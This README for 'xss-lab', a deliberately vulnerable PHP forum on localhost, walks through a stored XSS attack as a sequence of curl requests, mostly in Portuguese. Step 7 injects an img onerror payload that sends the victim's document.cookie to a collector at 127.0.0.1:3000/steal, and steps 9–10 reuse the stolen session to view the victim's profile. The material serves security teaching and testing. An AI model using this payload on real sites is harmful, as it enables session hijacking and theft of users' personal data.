# xss-lab
Simple xss vulnerable web forum application aimed to test ways to execute stored xss attacks

how to run it:
```bash
php -S localhost:8000 -t src
```

```
docker-compose up --build --force-recreated
```

1 - como vitima: Acessar o site

```bash
curl 'http://localhost:8000/' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -b 'PHPSESSID=a8ee3584428283a150ba81368f8caac1' \
  -H 'DNT: 1' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: none' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"'
```

2 - como vitima: criar uma conta no fórum

```bash
curl 'http://localhost:8000/index.php?c=auth&a=doRegister' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryyX6j7G43wEL5QJN9' \
  -b 'PHPSESSID=9f3dc3c7f4c72ac0db15a1c23796f22d' \
  -H 'DNT: 1' \
  -H 'Origin: http://localhost:8000' \
  -H 'Referer: http://localhost:8000/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"' \
  --data-raw $'------WebKitFormBoundaryyX6j7G43wEL5QJN9\r\nContent-Disposition: form-data; name="name"\r\n\r\njoao\r\n------WebKitFormBoundaryyX6j7G43wEL5QJN9\r\nContent-Disposition: form-data; name="email"\r\n\r\njoao@dasneves\r\n------WebKitFormBoundaryyX6j7G43wEL5QJN9\r\nContent-Disposition: form-data; name="age"\r\n\r\n28\r\n------WebKitFormBoundaryyX6j7G43wEL5QJN9\r\nContent-Disposition: form-data; name="photo"; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n------WebKitFormBoundaryyX6j7G43wEL5QJN9\r\nContent-Disposition: form-data; name="password"\r\n\r\ntest123@\r\n------WebKitFormBoundaryyX6j7G43wEL5QJN9--\r\n'

```

3 - como vitima: efetuar login

```bash
curl 'http://localhost:8000/index.php?c=auth&a=doLogin' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=a8ee3584428283a150ba81368f8caac1' \
  -H 'DNT: 1' \
  -H 'Origin: http://localhost:8000' \
  -H 'Referer: http://localhost:8000/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"' \
  --data-raw 'email=joao%40dasneves&password=test123%40'
```

4 - como vitima: clicar em criar um post

```bash
curl 'http://localhost:8000/index.php?c=thread&a=createForm' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Connection: keep-alive' \
  -b 'PHPSESSID=a8ee3584428283a150ba81368f8caac1' \
  -H 'DNT: 1' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=index' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"'
```

4 -  como vitima: publicar o post

```bash
curl 'http://localhost:8000/index.php?c=thread&a=create' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=a8ee3584428283a150ba81368f8caac1' \
  -H 'DNT: 1' \
  -H 'Origin: http://localhost:8000' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=createForm' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"' \
  --data-raw 'title=test&content=test'
```

5 - como  atacante: criar uma conta
```bash
curl 'http://localhost:8000/index.php?c=auth&a=doRegister' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryY3BZEuzGf1OdZreF' \
  -b 'PHPSESSID=2bfedd0428ddb4aa91b2e1fc78ef76a8' \
  -H 'DNT: 1' \
  -H 'Origin: http://localhost:8000' \
  -H 'Referer: http://localhost:8000/' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"' \
  --data-raw $'------WebKitFormBoundaryY3BZEuzGf1OdZreF\r\nContent-Disposition: form-data; name="name"\r\n\r\natacante\r\n------WebKitFormBoundaryY3BZEuzGf1OdZreF\r\nContent-Disposition: form-data; name="email"\r\n\r\natacante@domal\r\n------WebKitFormBoundaryY3BZEuzGf1OdZreF\r\nContent-Disposition: form-data; name="age"\r\n\r\n28\r\n------WebKitFormBoundaryY3BZEuzGf1OdZreF\r\nContent-Disposition: form-data; name="photo"; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n------WebKitFormBoundaryY3BZEuzGf1OdZreF\r\nContent-Disposition: form-data; name="password"\r\n\r\ntest123\r\n------WebKitFormBoundaryY3BZEuzGf1OdZreF--\r\n'
```

6 - como atacante: acessar um post da vitima

```bash
curl 'http://localhost:8000/index.php?c=thread&a=view&id=6a0e8dfd60e63' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Connection: keep-alive' \
  -b 'PHPSESSID=2bfedd0428ddb4aa91b2e1fc78ef76a8' \
  -H 'DNT: 1' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=index' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"'
```

7 - como atacante: inserir um comentário infectado

```bash
curl 'http://localhost:8000/index.php?c=thread&a=comment' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=2bfedd0428ddb4aa91b2e1fc78ef76a8' \
  -H 'DNT: 1' \
  -H 'Origin: http://localhost:8000' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=view&id=6a0e8dfd60e63' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"' \
  --data-raw 'id=6a0e8dfd60e63&text=%3Cimg+src%3Dx+onerror%3D%22new+Image%28%29.src%3D%27http%3A%2F%2F127.0.0.1%3A3000%2Fsteal%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%22%3E'
```

8 - como vitima: (logado no sistema) acessar post com comentário infectado

```bash
curl 'http://localhost:8000/index.php?c=thread&a=view&id=6a0e8dfd60e63' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -b 'PHPSESSID=a8ee3584428283a150ba81368f8caac1' \
  -H 'DNT: 1' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=index' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"'
```

9 - como atacante: acessar sistema espião (attack-application), coletar token da sessão vitima

10 - como atacante: acessar rota de perfil com o token de sessão da vitima:

```bash
curl 'http://localhost:8000/index.php?c=user&a=profile' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -b 'PHPSESSID=2bfedd0428ddb4aa91b2e1fc78ef76a8' \
  -H 'DNT: 1' \
  -H 'Referer: http://localhost:8000/index.php?c=thread&a=view&id=6a0e8dfd60e63' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Windows"'
```

o atacante agora tem acesso ao email, foto de perfil, nome, e idade da vitima